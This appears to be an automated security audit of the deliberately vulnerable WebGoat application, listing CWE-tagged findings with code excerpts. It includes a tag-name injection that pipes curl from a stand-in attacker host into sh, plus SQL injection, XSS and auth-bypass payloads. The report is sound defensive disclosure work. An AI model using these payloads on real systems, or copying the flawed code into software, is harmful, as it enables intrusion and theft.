
## .github/workflows/build.yml



### [HIGH] Untrusted code execution via pre-commit hooks in pull_request workflow
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-94
- **Evidence**:
```
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
```
- **Explanation**: The workflow is triggered by `pull_request` and checks out the PR head with `actions/checkout`. `pre-commit/action` then installs and runs hooks from the checked-out `.pre-commit-config.yaml`. An attacker can submit a PR containing a malicious hook, such as a local hook or a hook repository that downloads and executes code, causing arbitrary command execution in the CI runner. The job has access to `GITHUB_TOKEN`, allowing token exfiltration, repository compromise, or supply-chain attacks. The `paths-ignore` filter does not prevent this because an attacker can include a non-ignored file such as `.pre-commit-config.yaml`.

### [HIGH] Untrusted local action execution in pull_request workflow
- **File**: `.github/workflows/build.yml:25`
- **CWE**: CWE-913
- **Evidence**:
```
              -   name: Setup Java
                  uses: ./.github/actions/java-setup
                  with:
                      cache: ""
```
- **Explanation**: For `pull_request` events, the checked-out workspace is the PR code. Local actions are resolved from that workspace, so a PR can modify or replace `.github/actions/java-setup` with arbitrary steps. When the workflow runs this action, the attacker-controlled code executes in the CI environment with `GITHUB_TOKEN` available. The same pattern is also used in the build job at line 43.

### [MEDIUM] Missing least-privilege GITHUB_TOKEN permissions
- **File**: `.github/workflows/build.yml:1`
- **CWE**: CWE-732
- **Evidence**:
```
name: "Main / Pull requests build"
on:
    pull_request:
        paths-ignore:
            - '.txt'
            - 'LICENSE'
            - 'docs/**'
        branches: [ main ]
    push:
        branches:
            - main
```
- **Explanation**: The workflow does not define a top-level `permissions` key, so `GITHUB_TOKEN` is issued with the repository's default permissions. Depending on repository visibility and organization settings, this can include write access to contents, pull requests, or packages. Any code execution in the workflow, including the untrusted PR code paths above, can then abuse an overly privileged token to modify the repository, push code, or access other protected resources.

## .github/workflows/release.yml



### HIGH OS command injection via GitHub Actions tag name
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
          echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
          WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
          echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: The workflow is triggered by tag push and interpolates `github.ref_name` into shell commands without validation or quoting. An attacker who can push a tag can create a tag containing shell metacharacters, for example `v1.0$(curl attacker.example|sh)` or `v1.0;curl attacker.example|sh`. GitHub Actions expands the expression before the shell executes the step, allowing arbitrary command execution in the `release` job. The job has `GITHUB_TOKEN` with `contents: write` and DockerHub credentials, so the attacker can exfiltrate secrets, create malicious release artifacts, or push malicious Docker images.

## Dockerfile



_No vulnerabilities found._

## pom.xml



## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java



### CRITICAL Insecure deserialization leading to command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();

  // do something with the data
  log.info("restoring task: {}", taskName);
  log.info("restoring time: {}", requestedExecutionTime);

  if (requestedExecutionTime != null
      && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
          || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
    // do nothing is the time is not within 10 minutes after the object has been created
    log.debug(this.toString());
    throw new IllegalArgumentException("outdated");
  }

  // condition is here to prevent you from destroying the goat altogether
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
      BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
      String line = null;
      while ((line = in.readLine()) != null) {
        log.info(line);
      }
    } catch (IOException e) {
      log.error("IO Exception", e);
    }
  }
}
```
- **Explanation**: An attacker who can supply a serialized `VulnerableTaskHolder` object can control the deserialized `taskAction` and `requestedExecutionTime` fields. During deserialization, `readObject` executes `taskAction` via `Runtime.getRuntime().exec`. The time check can be bypassed by setting `requestedExecutionTime` to `null` or to a current time within the allowed window, and the command check only restricts execution to `sleep`/`ping` commands with short arguments. This still allows unauthorized OS command execution with attacker-controlled arguments, enabling denial of service, network probing, or other environment-specific abuse.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java



### HIGH Path traversal in Thymeleaf template resolver
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:86`
- **CWE**: CWE-22
- **Evidence**:
```
try (var is =
    resourceLoader.getResource("classpath:" + resourceName).getInputStream()) {
  return new StringTemplateResource(
      new String(is.readAllBytes(), StandardCharsets.UTF_8));
}
```
- **Explanation**: The resolver builds a Spring resource location by concatenating the unvalidated Thymeleaf template/resource name to `classpath:`. Template names can be dynamic (for example via `th:include`/`th:insert` expressions or controller-returned view names). An attacker who can influence that name can supply traversal sequences or arbitrary classpath paths. The resolver then returns the located resource as a `StringTemplateResource`, causing the application to process and render it. This allows disclosure of arbitrary classpath resources such as configuration files, secrets, or other lessons' templates, and may allow reading files outside the classpath if the classloader resolves `../` against file-based classpath entries.

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java



### [HIGH] Plaintext password handling via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
    @Bean
    public NoOpPasswordEncoder passwordEncoder() {
      return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
    }
```
- **Explanation**: The configured password encoder performs no hashing or salted digest. User credentials are compared in plaintext, implying plaintext storage in the user store. If the database, backup, or logs are compromised, an attacker obtains usable passwords and can take over accounts.

### [MEDIUM] CSRF protection disabled globally
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: The application uses cookie-based session authentication (form login) but disables CSRF protection for all requests. An attacker can host a malicious page that submits state-changing requests (e.g., to `/service/admin/**` or other authenticated endpoints) on behalf of a logged-in user or administrator, causing unintended actions or data modification.

### [MEDIUM] Unauthenticated access to Spring Boot Actuator endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
                  auth.requestMatchers(
                          "/favicon.ico",
                          "/css/**",
                          "/images/**",
                          "/js/**",
                          "/fonts/**",
                          "/plugins/**",
                          "/proxy.pac",
                          "/registration",
                          "/register.mvc",
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: The security filter permits all requests under `/actuator` without authentication. If any Actuator endpoint is exposed (e.g., `env`, `heapdump`, `metrics`, or `shutdown`), an unauthenticated attacker can read configuration/secrets, download heap dumps, or perform denial of service.

### [MEDIUM] Unauthenticated mail delivery endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
                      .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: `POST /mail` is public even though mailbox reading requires authentication. An attacker can send arbitrary mail delivery requests to user mailboxes without authentication, enabling spam, phishing, or manipulation of lesson state/data integrity.

### [LOW] Security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security header protection removes `X-Content-Type-Options`, `X-Frame-Options`, HSTS, CSP, and related headers. This weakens defenses against clickjacking, MIME sniffing, XSS amplification, and transport downgrade.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java



### HIGH Broken access control: unauthorized mass deletion of all mailbox data
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-285
- **Evidence**:
```
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The endpoint deletes every mailbox record in the repository without scoping the operation to the authenticated user or performing any authorization check. Any caller that can reach `DELETE /mail` can destroy mailbox data for all users, causing denial of service and loss of data integrity.

### MEDIUM Broken access control: unauthorized email injection with attacker-controlled sender and recipient
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-285
- **Evidence**:
```
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The endpoint accepts an arbitrary `Email` object and persists it without binding the sender to the authenticated principal or validating that the caller is allowed to create mail for the chosen recipient. An attacker can inject mail into any user's mailbox, spoof the sender, and deliver phishing or malicious content. This enables unauthorized message injection and social engineering against other users.

## src/main/java/org/owasp/webgoat/container/users/UserService.java



### CRITICAL SQL injection in schema creation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a SQL statement. If an attacker can control the username, for example through user registration or an administrative user-creation endpoint, they can break out of the quoted identifier and inject arbitrary SQL. Because the statement is executed with `dba` authorization, successful injection can lead to arbitrary database operations, data disclosure, data destruction, or privilege escalation.

### HIGH Plaintext password storage during password reset
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```
userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The reset password is stored in the user record without hashing or salting, and the surrounding comment states that WebGoat uses `NoOpPasswordEncoder`. This means credentials are kept in cleartext in the database. Any database compromise, backup exposure, or accidental log disclosure would expose all user passwords, enabling direct account takeover and credential reuse.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java



### CRITICAL Authentication bypass due to insufficient validation of submitted security questions
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287
- **Evidence**:
```
    public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
      // short circuit if no questions are submitted
      if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
        return false;
      }
  
      if (submittedQuestions.containsKey("secQuestion0")
          && !submittedQuestions
              .get("secQuestion0")
              .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
        return false;
      }
  
      if (submittedQuestions.containsKey("secQuestion1")
          && !submittedQuestions
              .get("secQuestion1")
              .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
        return false;
      }
  
      // else
      return true;
    }
```
- **Explanation**: An attacker can satisfy the size check with any two entries, for example `{"a":"1","b":"2"}`. Because neither `secQuestion0` nor `secQuestion1` is present, both conditional answer checks are skipped and the method returns `true`. The same flaw also allows bypass with one correct answer plus a dummy key. This permits account verification without valid security-question answers, enabling account takeover.

### MEDIUM Hardcoded security-question answers
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:18`
- **CWE**: CWE-798
- **Evidence**:
```
      userSecQuestions.put("secQuestion0", "Dr. Watson");
      userSecQuestions.put("secQuestion1", "Baker Street");
```
- **Explanation**: The expected answers to security questions are hard-coded in the application. Anyone with access to the source code, build artifact, or decompiled class can read the answers and use them to authenticate or bypass account recovery controls.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java



### [CRITICAL] SQL injection in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43`
- **CWE**: CWE-89
- **Evidence**:
```
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The code builds the SQL query by concatenating the `password_login` request parameter directly into the statement. Although `PreparedStatement` is used, no bind parameters are applied, so the input is interpreted as SQL. An attacker can send `username_login=Larry` to pass the early check and supply a payload such as `password_login=x' OR '1'='1`, causing the query to return a row and return the success response with the challenge flag. This allows authentication bypass and potential blind SQL injection against the database.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java



### MEDIUM Weak RSA public exponent in key generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-326
- **Evidence**:
```
      KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
      RSAKeyGenParameterSpec kpgSpec =
          new RSAKeyGenParameterSpec(
              2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
      keyPairGenerator.initialize(kpgSpec);
```
- **Explanation**: The RSA public exponent is randomly selected from a small set that includes 3 and 5. Small public exponents weaken RSA, especially when combined with the PKCS#1 v1.5 signatures used in this class, and can enable chosen-message or existential signature forgery under known small-e attacks. An attacker who obtains or influences a generated key with a small exponent can compromise the signature guarantees. Use a standard exponent such as 65537.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java



### [MEDIUM] Use of broken MD5 hash algorithm
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is cryptographically broken and should not be used for security-sensitive hashing. The hash is unsalted and returned to the client, allowing an attacker to perform offline dictionary or rainbow-table attacks to recover the secret, especially because the secret is drawn from a small known set.

### [LOW] Hard-coded secret values
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The valid secrets are hard-coded in the source. Anyone with access to the source or decompiled bytecode can enumerate all possible values and trivially satisfy the assignment; if these values were used as real credentials, they could be used to authenticate or access protected functionality.

### [LOW] Predictable random selection of secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not cryptographically secure. Its seed and output sequence can be predicted by an attacker who observes enough values or knows the approximate seed, allowing prediction of the selected secret. The same issue exists at line 55, and the very small secret space further reduces entropy.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java



### CRITICAL Private key disclosure
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:49`
- **CWE**: CWE-200
- **Evidence**:
```java
    @RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
    @ResponseBody
    public String getPrivateKey(HttpServletRequest request)
        throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

      String privateKey = (String) request.getSession().getAttribute("privateKeyString");
      if (privateKey == null) {
        KeyPair keyPair = CryptoUtil.generateKeyPair();
        privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
        request.getSession().setAttribute("privateKeyString", privateKey);
        request.getSession().setAttribute("keyPair", keyPair);
      }
      return privateKey;
    }
```
- **Explanation**: The endpoint returns the session’s RSA private key in PEM format to the client. Any caller that can reach this endpoint can obtain the private key and use it to generate valid signatures, including the signature verified by `/crypto/signing/verify`. This defeats the purpose of server-side signature verification and allows an attacker to impersonate the key owner or forge signed data. Private keys must never be exposed to clients.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java



### CRITICAL Insecure Deserialization
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:45`
- **CWE**: CWE-502
- **Evidence**:
```
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The endpoint deserializes user-controlled data without any class allowlist or `ObjectInputFilter`. An attacker can submit a Base64-encoded malicious serialized Java object in the `token` parameter. During `readObject()`, the JVM may instantiate attacker-controlled classes and execute gadget chains present on the classpath, leading to remote code execution, data theft, or denial of service.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java



### HIGH Predictable session identifiers enable session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:29`
- **CWE**: CWE-330
- **Evidence**:
```
    private static final Supplier<String> GENERATE_SESSION_ID =
        () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: The session identifier is built from a simple incrementing counter and the current timestamp. The counter is initialized with `new Random()` at line 25, which is not cryptographically secure, and the resulting IDs are sequential and easy to infer. An attacker who observes or can infer one session ID can predict nearby IDs and present them to `authenticate()`, which treats any ID present in `sessions` as valid and returns an authenticated `Authentication` object. This allows session hijacking or unauthorized authenticated access.

### HIGH Authenticated sessions are created without authentication
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:56`
- **CWE**: CWE-287
- **Evidence**:
```
      if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
        Authentication authentication = AUTHENTICATION_SUPPLIER.get();
        authentication.setAuthenticated(true);
        addSession(authentication.getId());
      }
```
- **Explanation**: `authorizedUserAutoLogin()` is invoked from `authenticate()` and, with a 25% probability, creates a new session ID, marks it as authenticated, and stores it without verifying any user credentials or authorization. Because the session IDs are predictable (see above), an attacker can trigger this code path and brute-force or guess the newly created authenticated session ID, then call `authenticate()` with that ID to obtain an authenticated session. This is an authentication bypass / session hijacking weakness.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java



### [HIGH] Insecure Direct Object Reference (IDOR) in profile update endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
  // everyone, right?
  // Except that this is a vulnerable app ... so we will
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: An authenticated attacker can supply an arbitrary `userId` in the URL path and a matching or different `userId` in the JSON body. The endpoint does not verify that the target `userId` belongs to the authenticated user or that the user is authorized to edit that profile. It constructs a `UserProfile` from the attacker-controlled path parameter and copies attacker-controlled `color` and `role` values into it. This allows unauthorized modification of another user's profile data and potential privilege escalation by setting a privileged role.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java



### [HIGH] Insecure Direct Object Reference (IDOR)
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:51`
- **CWE**: CWE-639
- **Evidence**:
```
          UserProfile requestedProfile = new UserProfile(userId);
          // secure code would ensure there was a horizontal access control check prior to dishing up
          // the requested profile
          if (requestedProfile.getUserId() != null
              && requestedProfile.getUserId().equals("2342388")) {
            return success(this)
                .feedback("idor.view.profile.success")
                .output(requestedProfile.profileToMap().toString())
                .build();
```
- **Explanation**: The endpoint accepts a user-controlled `userId` and returns profile data without verifying that the authenticated session is authorized to access that profile. An attacker authenticated as `tom` can request another user's profile (e.g., `/IDOR/profile/2342388`) and retrieve unauthorized profile information, enabling horizontal privilege escalation and data disclosure.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java



## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java



### CRITICAL Weak JWT signing key allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-330
- **Evidence**:
```java
    public static final String[] SECRETS = {
      "victory", "business", "available", "shipping", "washington"
    };
    public static final String JWT_SECRET =
        TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HS256 signing key is derived from one of only five common words using non-cryptographic `java.util.Random`. The effective key space is trivially small, so an attacker can brute-force or enumerate the possible secrets. Once the correct `JWT_SECRET` is known, the attacker can forge a valid JWT containing the required claims and set `username` to `WebGoat`, then submit it to `/JWT/secret` to bypass authentication and gain unauthorized access.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java



### [CRITICAL] Hard-coded JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 HMAC signing key is embedded in source code and is the weak, reversible base64 representation of `"victory"`. Anyone who can read the source or the base64 value can forge valid JWTs, including tokens with `admin=true`, bypass authentication, reset votes, and access protected functionality.

### [HIGH] Login endpoint issues JWT without credential verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:110`
- **CWE**: CWE-287
- **Evidence**:
```
@GetMapping("/JWT/votings/login")
public void login(@RequestParam("user") String user, HttpServletResponse response) {
  if (validUsers.contains(user)) {
    Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
    claims.put("admin", "false");
    claims.put("user", user);
    String token =
        Jwts.builder()
            .setClaims(claims)
            .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
            .compact();
    Cookie cookie = new Cookie("access_token", token);
    response.addCookie(cookie);
```
- **Explanation**: The endpoint accepts a user name and immediately issues a signed access token without verifying a password or any other credential. An unauthenticated attacker can call it with a valid substring such as `Tom`, `Jerry`, or even an empty value, and obtain a token that grants user-level access to `/JWT/votings` and voting.

### [MEDIUM] Insecure JWT cookie attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-614
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The bearer token is stored in a cookie without `Secure`, `HttpOnly`, or `SameSite` attributes. If the application is served over HTTPS, missing `Secure` allows transmission over insecure channels. Missing `HttpOnly` allows client-side scripts to read the token during XSS, and missing `SameSite` increases CSRF risk for state-changing endpoints.

### [LOW] JWT tokens are issued without an expiration claim
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: No `exp` claim is set, and `iat` is set 10 days in the future. Once issued, tokens remain valid indefinitely and can be replayed. This increases the impact of token theft, cookie leakage, or the hard-coded signing key.

### [LOW] User validation uses substring containment
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-20
- **Evidence**:
```
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is `"TomJerrySylvester"`, so any substring, including the empty string or unintended values such as `TomJ`, passes the authentication check. This allows access with user names that are not explicitly intended and weakens the authentication decision.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java



### CRITICAL SQL injection in JWT kid header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
"SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the untrusted JWT header and concatenated into a JDBC query. An attacker can supply a crafted `kid` (for example, a `UNION SELECT` payload) to manipulate the key lookup, extract other signing keys, or force the parser to use an attacker-controlled key. This can allow forging a JWT with a trusted `username` claim and bypassing authentication or authorization.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java



### [HIGH] Sensitive information disclosure in logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```java
      log.info(
          "Password for Admin: {}",
          Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The application logs the Admin password in Base64-encoded form. Base64 is an encoding, not encryption, so anyone with access to application logs can trivially decode the value and obtain the valid Admin password. An attacker who can read logs can then authenticate to `/LogSpoofing/log-bleeding` with `username=Admin` and the recovered password, leading to unauthorized access.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java



### MEDIUM Reflected cross-site scripting via unsanitized username output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:32`
- **CWE**: CWE-79
- **Evidence**:
```
      username = username.replace("\n", "<br/>");
      if (username.contains("<p>") || username.contains("<div>")) {
        return failed(this).output("Try to think of something simple ").build();
      }
      if (username.indexOf("<br/>") < username.indexOf("admin")) {
        return success(this).output(username).build();
      }
```
- **Explanation**: The endpoint returns attacker-controlled `username` in the assignment result after only replacing newlines and blocking `<p>`/`<div>`. Because the result is rendered as HTML (evidenced by converting newlines to `<br/>`), an attacker can supply a payload such as `username=<br/>admin<img src=x onerror=alert(1)>` and `password=x`. The payload passes the checks and is reflected in the response, allowing script execution in a victim's browser when the crafted request is triggered. This can lead to session theft or malicious actions performed as the victim.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java



### [MEDIUM] Weak password hashing algorithm
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("SHA-256");
      // salting is good, but static & too predictable ... short too for a salt
      String salted = password + passwordSalt + username;
      // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
      byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
      return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: The code derives a password hash using a single iteration of SHA-256 with a static, predictable, and short salt. This is not a suitable password hashing method. If an attacker obtains the resulting `userHash` (for example through an API response, log, or missing access control), they can perform offline brute-force or dictionary attacks at high speed and recover the original password. Use a memory-hard or iterated key derivation function such as Argon2, bcrypt, scrypt, or PBKDF2 with a per-user random salt.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java



### LOW Hardcoded password salts
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-331
- **Evidence**:
```
    public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
    public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: These fixed, publicly visible strings are used as password salts. If they are applied to password hashing, they remove per-user randomness and allow an attacker who obtains password hashes to precompute rainbow tables or perform offline brute-force attacks more efficiently. Source-code disclosure also reveals the exact salt values, weakening password storage.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java



### [HIGH] Missing authorization on user creation endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) {
    log.error("Error creating new User", ex);
    return null;
  }
```
- **Explanation**: Any authenticated user can call this endpoint, including the `access-control/users-admin-fix` path, without an admin check. The method accepts an arbitrary `User` object and saves it. If the `User` model contains privileged fields such as `admin`, an attacker can set them to gain administrator privileges. Even without privileged fields, this allows unauthorized account creation and is a function-level access-control failure.

### [HIGH] Missing authorization on user listing endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:54`
- **CWE**: CWE-862
- **Evidence**:
```
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: This endpoint returns all users without checking the caller's role. The separate `users-admin-fix` endpoint explicitly requires `currentUser.isAdmin()`, indicating that this user data is intended to be admin-only. An attacker can enumerate all user accounts and obtain any sensitive fields exposed by `DisplayUser`, such as password-related values, enabling credential attacks or further privilege escalation.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java



### [MEDIUM] Open redirect
